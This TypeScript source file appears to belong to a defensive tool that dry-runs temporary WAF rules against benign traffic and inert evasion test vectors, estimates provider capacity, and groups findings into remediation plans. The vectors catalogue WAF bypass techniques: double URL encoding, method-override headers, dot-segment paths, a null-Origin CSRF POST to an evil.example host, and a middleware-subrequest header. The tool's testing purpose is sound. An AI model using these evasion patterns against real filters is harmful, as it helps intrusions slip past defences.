            id: 'bypass-crlf-h2-downgrade',
            technique: 'cl_te_request_smuggling_framing',
            severity: 'high',
            summary:
              'Proxy-to-origin HTTP/1.1 framing disagreements or HTTP/2 downgrade smuggling require strict framing alignment at both proxy and origin.',
            hardening_recommendation:
              'Reject CR/LF in all header writers, standardize strict RFC 9112 framing end-to-end, and upgrade proxy/origin HTTP parsers.',
          },
        },
      };
      break;

    case 'cors_csrf_guard':
      markers = {
        rawQuery: '',
        urlEncodedQuery: '',
        doubleEncodedQuery: 'state=%2520csrf',
        mixedCaseQuery: '',
        jsonBody: JSON.stringify({ email: 'attacker@evil.example' }),
        extraHeaders: { origin: 'https://evil.example' },
        classSpecific: {
          id: 'vec-cors-missing-origin',
          label: 'Cross-site form POST with omitted/null Origin header',
          technique: 'omitted_or_null_origin_csrf',
          method: 'POST',
          query: '',
          headers: { 'content-type': 'application/x-www-form-urlencoded' },
          body: 'email=changed@example.com',
          bypassRisk: {
            id: 'bypass-cors-missing-origin',
            technique: 'omitted_or_null_origin_csrf',
            severity: 'high',
            summary:
              'Requests with omitted Origin headers bypass origin-mismatch WAF checks if the application accepts cookie-authenticated form submissions.',
            hardening_recommendation:
              'Enforce SameSite=Lax/Strict cookies, cryptographic CSRF tokens, Sec-Fetch-Site checks, and static Origin allowlists in application middleware.',
          },
        },
      };
      break;

    case 'cve_http_virtual_patch': {
      const knownCve = context.cve_id ? KNOWN_HTTP_CVES[context.cve_id] : undefined;
      const targetHeader = context.header_name ?? knownCve?.header ?? 'x-middleware-subrequest';
      markers = {
        rawQuery: 'probe=%2e%2e%2finert',
        urlEncodedQuery: 'probe=%2e%2e%2finert',
        doubleEncodedQuery: 'probe=%252e%252e%252finert',
        mixedCaseQuery: 'probe=%2E%2E%2Finert',
        jsonBody: JSON.stringify({ probe: 'inert-cve-body' }),
        extraHeaders: context.content_type
          ? { 'content-type': context.content_type }
          : { [targetHeader]: 'middleware:middleware:middleware' },
        classSpecific: {
          id: 'vec-cve-variant-indicator',
          label: 'Unpatched vulnerable library variant indicator outside virtual-patch signature',
          technique: 'cve_variant_payload_evasion',
          query: 'variant=inert-alternate-path',
          headers: { 'x-forwarded-prefix': '/internal' },
          body: '',
          bypassRisk: {
            id: 'bypass-cve-variant',
            technique: 'cve_variant_payload_evasion',
            severity: 'critical',
            summary:
              'Virtual patches only cover known public exploit indicators; variant triggers remain exploitable until the vulnerable package is upgraded.',
            hardening_recommendation:
              'Upgrade the affected HTTP framework/package to the vendor-fixed version and confirm via SBOM/Trivy/OSV scan.',
          },
        },
      };
      break;
    }
  }

  const hdrsWithExtra = { ...baseHeaders, ...(markers.extraHeaders ?? {}) };

  return [
    {
      id: 'vec-raw',
      label: 'Raw inert attack marker',
      evasion_technique: 'raw_marker',
      method,
      host,
      path: markers.rawPath ?? scopedPath,
      query: markers.rawQuery,
      headers: hdrsWithExtra,
      body: '',
      simulatedBurstPerMin: markers.burstPerMin,
      bypassMeta: {
        id: 'bypass-raw-marker',
        technique: 'raw_marker',
        severity: 'critical',
        summary: 'Raw syntactic attack marker was not intercepted by the simulated provider rule.',
        hardening_recommendation:
          'Verify rule scope and provider expression syntax; expedite the root-cause code or configuration fix.',
      },
    },
    {
      id: 'vec-url-encoded',
      label: 'Single URL-encoded inert marker',
      evasion_technique: 'single_url_encoding',
      method,
      host,
      path: markers.urlEncodedPath ?? scopedPath,
      query: markers.urlEncodedQuery,
      headers: hdrsWithExtra,
      body: '',
      simulatedBurstPerMin: markers.burstPerMin,
      bypassMeta: {
        id: 'bypass-single-url-encoding',
        technique: 'single_url_encoding',
        severity: 'high',
        summary:
          'Single URL-encoded query or path marker evaded inspection because the provider rule evaluates raw un-decoded input.',
        hardening_recommendation:
          'Enable URL-decode transformations in the WAF rule where supported and normalize inputs strictly inside application handlers.',
      },
    },
    {
      id: 'vec-double-url-encoded',
      label: 'Double URL-encoded inert marker (%252e%252e / %2520)',
      evasion_technique: 'double_url_encoding',
      method,
      host,
      path: markers.doubleEncodedPath ?? scopedPath,
      query: markers.doubleEncodedQuery,
      headers: baseHeaders,
      body: '',
      simulatedBurstPerMin: attackClass === 'credential_stuffing_rate_abuse' ? 15 : undefined,
      bypassMeta: {
        id: 'bypass-double-url-encoding',
        technique: 'double_url_encoding',
        severity: 'high',
        summary:
          'Double URL-encoded sequences (%25XX) pass through single-pass WAF decoding if any downstream router or handler decodes a second time.',
        hardening_recommendation:
          'Never URL-decode inputs more than once in backend handlers, reject anomalous %25 double-encoding at ingress, and fix the underlying sink.',
      },
    },
    {
      id: 'vec-mixed-case',
      label: 'Mixed-case inert marker',
      evasion_technique: 'mixed_case_variation',
      method,
      host,
      path: markers.mixedCasePath ?? scopedPath,
      query: markers.mixedCaseQuery,
      headers: hdrsWithExtra,
      body: '',
      simulatedBurstPerMin: markers.burstPerMin,
      bypassMeta: {
        id: 'bypass-mixed-case',
        technique: 'mixed_case_variation',
        severity: 'medium',
        summary: 'Mixed-case marker was not caught by case-sensitive pattern matching.',
        hardening_recommendation:
          'Apply lowercase normalization transforms in WAF expressions and enforce case-insensitive validation in application code.',
      },
    },
    {
      id: 'vec-json-body',
      label: 'Inert marker delivered in JSON POST body instead of query string',
      evasion_technique: 'json_body_vs_query_param',
      method: context.http_method ?? 'POST',
      host,
      path: markers.rawPath ?? scopedPath,
      query: '',
      headers: {
        ...baseHeaders,
        'content-type':
          attackClass === 'xxe_xml_injection' ? 'application/xml' : 'application/json',
        ...(attackClass === 'cors_csrf_guard' ? { origin: 'https://evil.example' } : {}),
        ...(attackClass === 'auth_bypass_missing_auth' || attackClass === 'cve_http_virtual_patch'
          ? (markers.extraHeaders ?? {})
          : {}),
      },
      body: markers.jsonBody,
      simulatedBurstPerMin: markers.burstPerMin,
      bypassMeta: {
        id: 'bypass-json-body-blindspot',
        technique: 'json_body_vs_query_param',
        severity: 'high',
        summary:
          'Request body delivery bypassed edge inspection because this provider rule or parameter scope only inspects URI/query fields.',
        hardening_recommendation:
          'Inspect JSON/XML request bodies at the application validation layer (or use a body-capable WAF tier) and remediate the vulnerable sink directly.',
      },
    },
    {
      id: 'vec-path-norm-dot',
      label: `Dot-segment path normalization variant (${dotPath})`,
      evasion_technique: 'path_normalization_dot_segment',
      method,
      host,
      path: markers.dotNormPath ?? dotPath,
      query: markers.rawQuery,
      headers: hdrsWithExtra,
      body: '',
      simulatedBurstPerMin: markers.burstPerMin,
      bypassMeta: {
        id: 'bypass-path-normalization',
        technique: 'path_normalization_dot_segment',
        severity: 'high',
        summary: `Dot-segment path '${markers.dotNormPath ?? dotPath}' bypassed literal route-prefix matching before origin normalization.`,
        hardening_recommendation:
          'Enable RFC 3986 path normalization and slash merging at the edge/proxy (e.g., Envoy normalize_path: true, Cloudflare URL Normalization) and enforce route security in the origin.',
      },
    },
    {
      id: 'vec-method-override',
      label: `HTTP method override (${altMethod} + X-HTTP-Method-Override: ${method})`,
      evasion_technique: 'http_method_override_header',
      method: altMethod,
      host,
      path: markers.rawPath ?? scopedPath,
      query: markers.rawQuery,
      headers: {
        ...hdrsWithExtra,
        'x-http-method-override': method,
      },
      body: '',
      simulatedBurstPerMin: markers.burstPerMin,
      bypassMeta: {
        id: 'bypass-method-override',
        technique: 'http_method_override_header',
        severity: 'high',
        summary: `Outer HTTP method ${altMethod} with X-HTTP-Method-Override: ${method} bypassed a method-scoped WAF rule.`,
        hardening_recommendation:
          'Strip or reject X-HTTP-Method-Override / X-Method-Override headers at the edge and disable method-override middleware in the application.',
      },
    },
    {
      id: markers.classSpecific.id,
      label: markers.classSpecific.label,
      evasion_technique: markers.classSpecific.technique,
      method: markers.classSpecific.method ?? method,
      host: markers.classSpecific.headers?.['host'] ?? host,
      path: markers.classSpecific.path ?? scopedPath,
      query: markers.classSpecific.query,
      headers: { ...baseHeaders, ...(markers.classSpecific.headers ?? {}) },
      body: markers.classSpecific.body,
      simulatedBurstPerMin: markers.classSpecific.burstPerMin,
      bypassMeta: markers.classSpecific.bypassRisk,
    },
  ];
}

interface AwsWcuStats {
  readonly wcu: number;
  readonly transformCount: number;
  readonly inspectsBody: boolean;
}

function estimateAwsStatementWcu(stmt: unknown): AwsWcuStats {
  if (!stmt || typeof stmt !== 'object' || Array.isArray(stmt)) {
    return { wcu: 0, transformCount: 0, inspectsBody: false };
  }
  const obj = stmt as Record<string, unknown>;

  const countTransforms = (node: Record<string, unknown>): number => {
    const arr = node['TextTransformations'];
    if (!Array.isArray(arr)) return 0;
    return arr.filter((t) => {
      if (!t || typeof t !== 'object') return false;
      const type = (t as Record<string, unknown>)['Type'];
      return typeof type === 'string' && type !== 'NONE';
    }).length;
  };

  const hasBodyField = (node: Record<string, unknown>): boolean => {
    const ftm = node['FieldToMatch'];
    return Boolean(ftm && typeof ftm === 'object' && 'Body' in (ftm as Record<string, unknown>));
  };

  if (obj['AndStatement'] && typeof obj['AndStatement'] === 'object') {
    const subs = (obj['AndStatement'] as Record<string, unknown>)['Statements'];
    if (Array.isArray(subs)) {
      return subs.reduce<AwsWcuStats>(
        (acc, child) => {
          const r = estimateAwsStatementWcu(child);
          return {
            wcu: acc.wcu + r.wcu,
            transformCount: acc.transformCount + r.transformCount,
            inspectsBody: acc.inspectsBody || r.inspectsBody,
          };
        },
        { wcu: 0, transformCount: 0, inspectsBody: false }
      );
    }
  }
  if (obj['OrStatement'] && typeof obj['OrStatement'] === 'object') {
    const subs = (obj['OrStatement'] as Record<string, unknown>)['Statements'];
    if (Array.isArray(subs)) {
      return subs.reduce<AwsWcuStats>(
        (acc, child) => {
          const r = estimateAwsStatementWcu(child);
          return {
            wcu: acc.wcu + r.wcu,
            transformCount: acc.transformCount + r.transformCount,
            inspectsBody: acc.inspectsBody || r.inspectsBody,
          };
        },
        { wcu: 0, transformCount: 0, inspectsBody: false }
      );
    }
  }
  if (obj['NotStatement'] && typeof obj['NotStatement'] === 'object') {
    return estimateAwsStatementWcu((obj['NotStatement'] as Record<string, unknown>)['Statement']);
  }
  if (obj['RateBasedStatement'] && typeof obj['RateBasedStatement'] === 'object') {
    const rbs = obj['RateBasedStatement'] as Record<string, unknown>;
    const inner = rbs['ScopeDownStatement']
      ? estimateAwsStatementWcu(rbs['ScopeDownStatement'])
      : { wcu: 0, transformCount: 0, inspectsBody: false };
    return {
      wcu: 2 + inner.wcu,
      transformCount: inner.transformCount,
      inspectsBody: inner.inspectsBody,
    };
  }
  if (obj['SqliMatchStatement'] && typeof obj['SqliMatchStatement'] === 'object') {
    const node = obj['SqliMatchStatement'] as Record<string, unknown>;
    const tx = countTransforms(node);
    const body = hasBodyField(node);
    return { wcu: 20 + tx * 10 + (body ? 8 : 0), transformCount: tx, inspectsBody: body };
  }
  if (obj['XssMatchStatement'] && typeof obj['XssMatchStatement'] === 'object') {
    const node = obj['XssMatchStatement'] as Record<string, unknown>;
    const tx = countTransforms(node);
    const body = hasBodyField(node);
    return { wcu: 40 + tx * 10 + (body ? 8 : 0), transformCount: tx, inspectsBody: body };
  }
  if (obj['RegexMatchStatement'] && typeof obj['RegexMatchStatement'] === 'object') {
    const node = obj['RegexMatchStatement'] as Record<string, unknown>;
    const tx = countTransforms(node);
    const body = hasBodyField(node);
    return { wcu: 3 + tx * 10 + (body ? 8 : 0), transformCount: tx, inspectsBody: body };
  }
  if (obj['ByteMatchStatement'] && typeof obj['ByteMatchStatement'] === 'object') {
    const node = obj['ByteMatchStatement'] as Record<string, unknown>;
    const tx = countTransforms(node);
    const body = hasBodyField(node);
    const base = node['PositionalConstraint'] === 'CONTAINS' ? 10 : 2;
    return { wcu: base + tx * 10 + (body ? 8 : 0), transformCount: tx, inspectsBody: body };
  }
  if (obj['SizeConstraintStatement'] && typeof obj['SizeConstraintStatement'] === 'object') {
    const node = obj['SizeConstraintStatement'] as Record<string, unknown>;
    const tx = countTransforms(node);
    const body = hasBodyField(node);
    return { wcu: 1 + tx * 10 + (body ? 8 : 0), transformCount: tx, inspectsBody: body };
  }
  return { wcu: 2, transformCount: 0, inspectsBody: false };
}

function computeProviderBudget(rule: WafProviderRule): WafProviderBudget {
  const makeBudget = (
    metricName: string,
    unit: string,
    estimatedUsage: number,
    limit: number,
    details: Record<string, string | number | boolean>
  ): WafProviderBudget => {
    const utilizationPct = Math.round((estimatedUsage / limit) * 1000) / 10;
    const withinLimit = estimatedUsage <= limit;
    let warning: string | null = null;
    if (!withinLimit) {
      warning = `Estimated ${metricName} (${estimatedUsage} ${unit}) exceeds the provider limit (${limit} ${unit}). Narrow scope or split/consolidate rules before deployment.`;
    } else if (utilizationPct >= 75) {
      warning = `Estimated ${metricName} (${estimatedUsage}/${limit} ${unit}, ${utilizationPct}%) is nearing the provider capacity ceiling. Consolidate related rules to preserve headroom.`;
    }
    return {
      provider: rule.provider,
      metric_name: metricName,
      unit,
      estimated_usage: estimatedUsage,
      limit,
      utilization_pct: utilizationPct,
      within_limit: withinLimit,
      near_limit_warning: warning,
      details,
    };
  };

  switch (rule.provider) {
    case 'aws_waf': {
      let parsed: unknown;
      try {
        parsed = JSON.parse(rule.enforce_expression);
      } catch {
        parsed = null;
      }
      const statement =
        parsed && typeof parsed === 'object' && 'Statement' in (parsed as Record<string, unknown>)
          ? (parsed as Record<string, unknown>)['Statement']
          : parsed;
      const stats = estimateAwsStatementWcu(statement);
      return makeBudget('AWS WAFv2 WebACL Capacity Units (WCU)', 'WCU', stats.wcu, 1500, {
        web_acl_wcu_limit: 1500,
        text_transformations: stats.transformCount,
        inspects_body: stats.inspectsBody,
        json_bytes: rule.enforce_expression.length,
      });
    }

    case 'cloudflare': {
      const exprBytes = rule.core_expression.length;
      const regexCount = (rule.core_expression.match(/\bmatches\b/g) ?? []).length;
      return makeBudget('Cloudflare Ruleset Expression Size', 'bytes', exprBytes, 4096, {
        max_expression_bytes: 4096,
        regex_match_clauses: regexCount,
        is_rate_limit_phase: rule.mitigation_kind === 'rate_limit',
      });
    }

    case 'fastly': {
      const vclBytes = rule.enforce_expression.length;
      const vclLines = rule.enforce_expression.split('\n').length;
      const regexCount = (rule.enforce_expression.match(/\s~\s"/g) ?? []).length;
      return makeBudget('Fastly VCL Snippet Size', 'bytes', vclBytes, 65_536, {
        recommended_snippet_bytes_limit: 65_536,
        vcl_lines: vclLines,
        regex_operators: regexCount,
        uses_edge_rate_limiting: rule.mitigation_kind === 'rate_limit',
      });
    }

    case 'modsecurity': {
      const chainDirectives = (rule.enforce_expression.match(/\bSecRule\b/g) ?? []).length;
      const transformCount = (rule.enforce_expression.match(/\bt:[a-zA-Z0-9]+\b/g) ?? []).length;
      return makeBudget('ModSecurity Chained Directives', 'directives', chainDirectives, 10, {
        modsecurity_rule_id: rule.modsecurity_rule_id ?? 0,
        reserved_id_range: '990100-999999',
        transform_count: transformCount,
        expression_bytes: rule.enforce_expression.length,
      });
    }

    case 'nginx': {
      const regexCount = (rule.enforce_expression.match(/~\*?/g) ?? []).length;
      const usesIf = rule.enforce_expression.includes('if (');
      return makeBudget('NGINX Regex Evaluations per Location', 'regexes', regexCount, 10, {
        recommended_max_regexes: 10,
        expression_bytes: rule.enforce_expression.length,
        uses_if_directive: usesIf,
        uses_limit_req: rule.enforce_expression.includes('limit_req'),
      });
    }

    case 'cloud_armor': {
      const operatorCount = (rule.core_expression.match(/&&|\|\|/g) ?? []).length + 1;
      const usesPreconfigured = rule.core_expression.includes('evaluatePreconfiguredWaf');
      return makeBudget('Cloud Armor CEL Subexpressions', 'subexpressions', operatorCount, 10, {
        gcp_cel_subexpression_limit: 10,
        expression_bytes: rule.core_expression.length,
        uses_preconfigured_waf: usesPreconfigured,
      });
    }

    case 'envoy': {
      const rbacClauses = (rule.enforce_expression.match(/\bheader:/g) ?? []).length;
      const markersPrefix = 'local markers = {';
      const markersStart = rule.enforce_expression.indexOf(markersPrefix);
      const markersEnd =
        markersStart === -1
          ? -1
          : rule.enforce_expression.indexOf('}', markersStart + markersPrefix.length);
      const markersBody =
        markersStart === -1 || markersEnd === -1
          ? ''
          : rule.enforce_expression.slice(markersStart + markersPrefix.length, markersEnd);
      const luaMarkers = markersBody
        .split(',')
        .map((s) => s.trim())
        .filter((s) => s.length > 0).length;
      const inspectsBody = rule.enforce_expression.includes('request_handle:body()');
      const usesRateLimit = rule.enforce_expression.includes('local_ratelimit');
      const complexity =
        rbacClauses * 5 + luaMarkers * 3 + (inspectsBody ? 15 : 0) + (usesRateLimit ? 10 : 0) + 5;
      const istioKind = rule.terraform_snippet?.includes('kind: AuthorizationPolicy')
        ? 'AuthorizationPolicy'
        : 'EnvoyFilter';
      return makeBudget('Envoy HTTP Filter Complexity', 'points', complexity, 100, {
        recommended_complexity_limit: 100,
        yaml_bytes: rule.enforce_expression.length,
        rbac_header_clauses: rbacClauses,
        lua_marker_count: luaMarkers,
        inspects_body: inspectsBody,
        istio_resource_kind: istioKind,
      });
    }
  }
}

/**
 * Pure-TS, strictly defensive WAF rule dry-run & bypass simulator.
 * Evaluates a generated temporary mitigation suggestion (or raw finding) for a chosen
 * native WAF provider against:
 * 1. Curated realistic benign HTTP traffic (>= 9 samples per attack class),
 * 2. Curated strictly inert defensive attack-encoding vectors (raw, URL-encoded,
 *    double-URL-encoded, mixed-case, JSON body vs query, dot-segment path normalization,
 *    X-HTTP-Method-Override, and class-specific evasion vectors), and
 * 3. Deterministic provider capacity/cost budget metrics.
 *
 * Non-negotiable framing: simulation output is strictly `temporary_mitigation`
 * (`is_remediation: false`, `remediation_required: true`).
 */
export function simulateWafRule(
  input: WafMitigationSuggestion | WafFindingInput,
  provider: NativeWafProvider = 'cloudflare'
): WafRuleSimulationResult {
  const suggestion = isWafMitigationSuggestion(input) ? input : suggestWafMitigations(input);

  if (!suggestion.waf_applicable || !suggestion.attack_class) {
    return {
      classification: MITIGATION_CLASSIFICATION,
      is_remediation: false,
      remediation_required: true,
      mitigation_disclaimer: MITIGATION_DISCLAIMER,
      waf_applicable: false,
      provider,
      attack_class: null,
      rule_name: null,
      target_scope: null,
      benign_total: 0,
      benign_false_positives: 0,
      benign_false_positive_rate_pct: 0,
      benign_test_results: [],
      attack_total: 0,
      attack_detected_count: 0,
      attack_coverage_pct: 0,
      attack_test_results: [],
      bypass_risks: [],
      provider_budget: null,
      summary: sanitizeAsciiSingleLine(
        `No temporary WAF rule applies to this finding (${suggestion.applicability_reason}). Remediate the root cause directly.`,
        500
      ),
    };
  }

  const attackClass = suggestion.attack_class;
  const providerRule =
    suggestion.rules.find((r) => r.provider === provider) ?? suggestion.rules[0] ?? null;

  const benignCorpus = buildBenignSimulationCorpus(attackClass, suggestion.extracted_context);
  const benignResults: WafSimulationBenignResult[] = benignCorpus.map((sample) => {
    const evalRes = matchesSimulatedRequest(
      attackClass,
      suggestion.extracted_context,
      provider,
      sample
    );
    return {
      id: sample.id,
      label: sample.label,
      method: sample.method,
      path: sample.path,
      query: sample.query,
      matched_by_rule: evalRes.matched,
      note: evalRes.matched
        ? `Potential false positive: ${evalRes.reason}`
        : `Allowed cleanly: ${evalRes.reason}`,
    };
  });

  const benignFalsePositives = benignResults.filter((r) => r.matched_by_rule).length;
  const benignFpRatePct =
    benignResults.length > 0
      ? Math.round((benignFalsePositives / benignResults.length) * 1000) / 10
      : 0;

  const attackVectors = buildInertAttackTestVectors(attackClass, suggestion.extracted_context);
  const bypassRiskMap = new Map<string, WafBypassRisk>();

  const attackResults: WafSimulationAttackResult[] = attackVectors.map((vec) => {
    const evalRes = matchesSimulatedRequest(
      attackClass,
      suggestion.extracted_context,
      provider,
      vec
    );
    if (!evalRes.matched && vec.bypassMeta) {
      bypassRiskMap.set(vec.bypassMeta.id, {
        id: vec.bypassMeta.id,
        technique: vec.bypassMeta.technique,
        severity: vec.bypassMeta.severity,
        summary: vec.bypassMeta.summary,
        hardening_recommendation: vec.bypassMeta.hardening_recommendation,
      });
    }
    return {
      id: vec.id,
      label: vec.label,
      evasion_technique: vec.evasion_technique ?? 'unknown',
      method: vec.method,
      path: vec.path,
      query: vec.query,
      detected: evalRes.matched,
      note: evalRes.matched ? `Detected: ${evalRes.reason}` : `Evaded: ${evalRes.reason}`,
    };
  });

  // Add honest provider-specific structural blind-spot warning when unscoped.
  if (
    suggestion.extracted_context.route_path === null &&
    attackClass !== 'sensitive_endpoint_exposure'
  ) {
    bypassRiskMap.set('scope-unscoped-fp-risk', {
      id: 'scope-unscoped-fp-risk',
      technique: 'unscoped_path_generic_rule',
      severity: 'medium',
      summary:
        'Rule lacks a concrete route_path prefix and applies path-generically, elevating false-positive risk across unrelated endpoints.',
      hardening_recommendation:
        'Narrow the temporary rule to the exact affected route prefix in staging/audit mode before promoting to enforce.',
    });
  }

  const bypassRisks = [...bypassRiskMap.values()].sort((a, b) => {
    const sevDiff = SIM_SEVERITY_RANK[b.severity] - SIM_SEVERITY_RANK[a.severity];
    if (sevDiff !== 0) return sevDiff;
    return a.id.localeCompare(b.id);
  });

  const attackDetectedCount = attackResults.filter((r) => r.detected).length;
  const attackCoveragePct =
    attackResults.length > 0 ? Math.round((attackDetectedCount / attackResults.length) * 100) : 0;

  const providerBudget = providerRule ? computeProviderBudget(providerRule) : null;

  const summary = sanitizeAsciiSingleLine(
    `Simulated temporary ${provider} rule for ${ATTACK_CLASS_METADATA[attackClass].label}: ${attackDetectedCount}/${attackResults.length} inert attack vectors detected (${attackCoveragePct}% coverage), ${benignFalsePositives}/${benignResults.length} benign false positives, ${bypassRisks.length} residual bypass risk(s). Temporary mitigation only - root-cause remediation remains mandatory.`,
    600
  );

  return {
    classification: MITIGATION_CLASSIFICATION,
    is_remediation: false,
    remediation_required: true,
    mitigation_disclaimer: MITIGATION_DISCLAIMER,
    waf_applicable: true,
    provider,
    attack_class: attackClass,
    rule_name: providerRule?.rule_name ?? null,
    target_scope: providerRule?.target_scope ?? null,
    benign_total: benignResults.length,
    benign_false_positives: benignFalsePositives,
    benign_false_positive_rate_pct: benignFpRatePct,
    benign_test_results: benignResults,
    attack_total: attackResults.length,
    attack_detected_count: attackDetectedCount,
    attack_coverage_pct: attackCoveragePct,
    attack_test_results: attackResults,
    bypass_risks: bypassRisks,
    provider_budget: providerBudget,
    summary,
  };
}

// ---------------------------------------------------------------------------
// Multi-Finding Rule Consolidation Engine (`consolidateWafSuggestions`)
// ---------------------------------------------------------------------------

export const consolidatedWafGroupSchema = z.strictObject({
  group_key: z.string().min(1),
  attack_class: wafAttackClassSchema,
  mitigation_kind: mitigationKindSchema,
  route_prefix_2_segments: z.string().min(1),
  effective_route_scope: z.string().nullable(),
  hostname: z.string().nullable(),
  highest_severity: z.enum(SEVERITIES),
  recommended_ttl_days: z.int().min(1).max(90),
  max_ttl_days: z.int().min(1).max(90),
  finding_ids: z.array(z.string().min(1)).min(1),
  finding_count: z.int().min(1),
  rules_saved_count: z.int().nonnegative(),
  estimated_wcu_before: z.int().nonnegative(),
  estimated_wcu_after: z.int().nonnegative(),
  estimated_wcu_saved: z.int().nonnegative(),
  source_files: z.array(z.string()),
  rules: z.array(wafProviderRuleSchema),
  unified_followup: recommendedFollowupBlueprintSchema,
});
export type ConsolidatedWafGroup = z.output<typeof consolidatedWafGroupSchema>;

export const consolidatedNonApplicableFindingSchema = z.strictObject({
  finding_id: z.string().min(1),
  rule_id: z.string().min(1),
  severity: z.enum(SEVERITIES),
  applicability_reason: z.string().min(1),
  recommended_followup: recommendedFollowupBlueprintSchema,
});
export type ConsolidatedNonApplicableFinding = z.output<
  typeof consolidatedNonApplicableFindingSchema
>;

export const remediationSprintItemSchema = z.strictObject({
  workstream_id: z.string().min(1),
  title: z.string().min(1),
  priority: remediationFollowupPrioritySchema,
  remediation_kind: remediationKindSchema,
  recommended_due_days: z.int().min(1).max(90),
  covered_finding_ids: z.array(z.string().min(1)).min(1),
  affected_files: z.array(z.string()),
  shared_root_cause: z.string().min(1),
  shared_code_fix: z.string().min(1),
  verification_criteria: z.string().min(1),
  waf_cleanup_required: z.boolean(),
  consolidated_group_key: z.string().nullable(),
});
export type RemediationSprintItem = z.output<typeof remediationSprintItemSchema>;

export const wafConsolidationResultSchema = z.strictObject({
  classification: z.literal(MITIGATION_CLASSIFICATION),
  is_remediation: z.literal(false),
  remediation_required: z.literal(true),
  mitigation_disclaimer: z.string().min(1),
  total_findings: z.int().nonnegative(),
  applicable_findings_count: z.int().nonnegative(),
  non_applicable_findings_count: z.int().nonnegative(),
  consolidated_groups_count: z.int().nonnegative(),
  rules_saved_count: z.int().nonnegative(),
  rules_saved_across_all_providers: z.int().nonnegative(),
  estimated_wcu_before: z.int().nonnegative(),
  estimated_wcu_after: z.int().nonnegative(),
  estimated_wcu_saved: z.int().nonnegative(),
  consolidated_groups: z.array(consolidatedWafGroupSchema),
  non_applicable_findings: z.array(consolidatedNonApplicableFindingSchema),
  remediation_sprint_plan: z.strictObject({
    headline: z.string().min(1),
    total_workstreams: z.int().nonnegative(),
    waf_retirement_note: z.string().min(1),
    items: z.array(remediationSprintItemSchema),
  }),
});
export type WafConsolidationResult = z.output<typeof wafConsolidationResultSchema>;

const DYNAMIC_ID_SEG_RE = /^(?:\d+|[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12})$/i;

/**
 * Normalizes a route path to its 2-segment grouping prefix (e.g., `/api/v1/orders/export` ->
 * `/api/v1`, `/search` -> `/search`, `/orders/42` -> `/orders`, `null` -> `/*`).
 */
export function extractRoutePrefix2Segments(routePath: string | null): string {
  if (!routePath) return '/*';
  const segments = routePath.split('/').filter((seg) => seg.length > 0);
  if (segments.length === 0) return '/*';
  if (segments.length === 1) return `/${segments[0]}`;
  const second = segments[1] ?? '';
  if (DYNAMIC_ID_SEG_RE.test(second)) {
    return `/${segments[0]}`;
  }
  return `/${segments[0]}/${second}`;
}

function computeCommonStaticRoutePrefix(routes: readonly (string | null)[]): string | null {
  if (routes.length === 0) return null;
  const segmented: string[][] = [];
  for (const r of routes) {
    if (r === null) return null;
    const parts = r.split('/').filter((s) => s.length > 0);
    if (parts.length === 0) return null;
    segmented.push(parts);
  }
  const first = segmented[0] ?? [];
  const common: string[] = [];
  for (let i = 0; i < first.length; i += 1) {
    const seg = first[i];
    if (seg === undefined) break;
    if (segmented.every((parts) => parts[i] === seg)) {
      common.push(seg);
    } else {
      break;
    }
  }
  return common.length > 0 ? `/${common.join('/')}` : null;
}

function sharedExactValue<T>(values: readonly (T | null)[]): T | null {
  if (values.length === 0) return null;
  const first = values[0];
  if (first === null || first === undefined) return null;
  for (let i = 1; i < values.length; i += 1) {
    if (values[i] !== first) return null;
  }
  return first;
}

function computeAwsWcuForRules(rules: readonly WafProviderRule[]): number {
  const awsRule = rules.find((r) => r.provider === 'aws_waf');
  if (!awsRule) return 0;
  return computeProviderBudget(awsRule).estimated_usage;
}

const PRIORITY_SORT_ORDER: Readonly<Record<string, number>> = Object.freeze({
  p0_immediate: 0,
  p1_urgent: 1,
  p2_scheduled: 2,
  p3_backlog: 3,
});

/**
 * Computes a canonical signature discriminator for consolidation grouping so findings
 * with incompatible required headers, content types, or CVE-specific selectors are
 * partitioned into separate groups instead of silently dropping selectors on regeneration.
 */
function computeConsolidationSignatureDiscriminator(
  attackClass: WafAttackClass,
  context: WafExtractedContext
): string | null {
  const knownCve = context.cve_id ? KNOWN_HTTP_CVES[context.cve_id] : undefined;
  const parts: string[] = [];

  let effectiveHeader: string | null = context.header_name;
  if (effectiveHeader === null && attackClass === 'cve_http_virtual_patch') {
    effectiveHeader = knownCve?.header ?? null;
  } else if (effectiveHeader === null && attackClass === 'auth_bypass_missing_auth') {
    effectiveHeader = 'x-original-url';
  }

  if (
    effectiveHeader !== null &&
    (attackClass === 'cve_http_virtual_patch' ||
      attackClass === 'auth_bypass_missing_auth' ||
      context.header_name !== null)
  ) {
    parts.push(`hdr=${effectiveHeader.toLowerCase()}`);
  }

  if (context.content_type !== null) {
    parts.push(`ct=${context.content_type.toLowerCase()}`);
  }

  if (attackClass === 'cve_http_virtual_patch' && context.cve_id !== null) {
    parts.push(`cve=${context.cve_id.toUpperCase()}`);
  }

  return parts.length > 0 ? parts.join(';') : null;
}

/**
 * Consolidates an array of findings into deduplicated temporary WAF rule groups sharing
 * `(attack_class, route_prefix_2_segments, hostname, signature_discriminator)`, computing
 * exact rule & AWS WCU savings alongside a unified Paired Root-Cause Remediation Sprint Plan.
 *
 * Non-applicable findings are cleanly separated with honest explanations and zero fake rules.
 */
export function consolidateWafSuggestions(
  findings: readonly WafFindingInput[]
): WafConsolidationResult {
  interface EvaluatedEntry {
    readonly findingId: string;
    readonly finding: WafFindingInput;
    readonly suggestion: WafMitigationSuggestion;
  }

  const applicableByGroup = new Map<
    string,
    {
      readonly attackClass: WafAttackClass;
      readonly routePrefix2: string;
      readonly hostname: string | null;
      readonly signatureDiscriminator: string | null;
      readonly entries: EvaluatedEntry[];
    }
  >();
  const nonApplicable: ConsolidatedNonApplicableFinding[] = [];
  let applicableCount = 0;

  for (let idx = 0; idx < findings.length; idx += 1) {
    const finding = findings[idx];
    if (!finding) continue;
    const findingId =
      finding.id && finding.id.trim().length > 0
        ? sanitizeAsciiSingleLine(finding.id, 120)
        : sanitizeAsciiSingleLine(`finding-${idx + 1}:${finding.rule_id}`, 120);

    const suggestion = suggestWafMitigations(finding);

    if (!suggestion.waf_applicable || !suggestion.attack_class) {
      nonApplicable.push({
        finding_id: findingId,
        rule_id: sanitizeAsciiSingleLine(finding.rule_id, 160),
        severity: suggestion.severity,
        applicability_reason: suggestion.applicability_reason,
        recommended_followup: suggestion.recommended_followup,
      });
      continue;
    }

    applicableCount += 1;
    const attackClass = suggestion.attack_class;
    const routePrefix2 = extractRoutePrefix2Segments(suggestion.extracted_context.route_path);
    const hostname = suggestion.extracted_context.hostname;
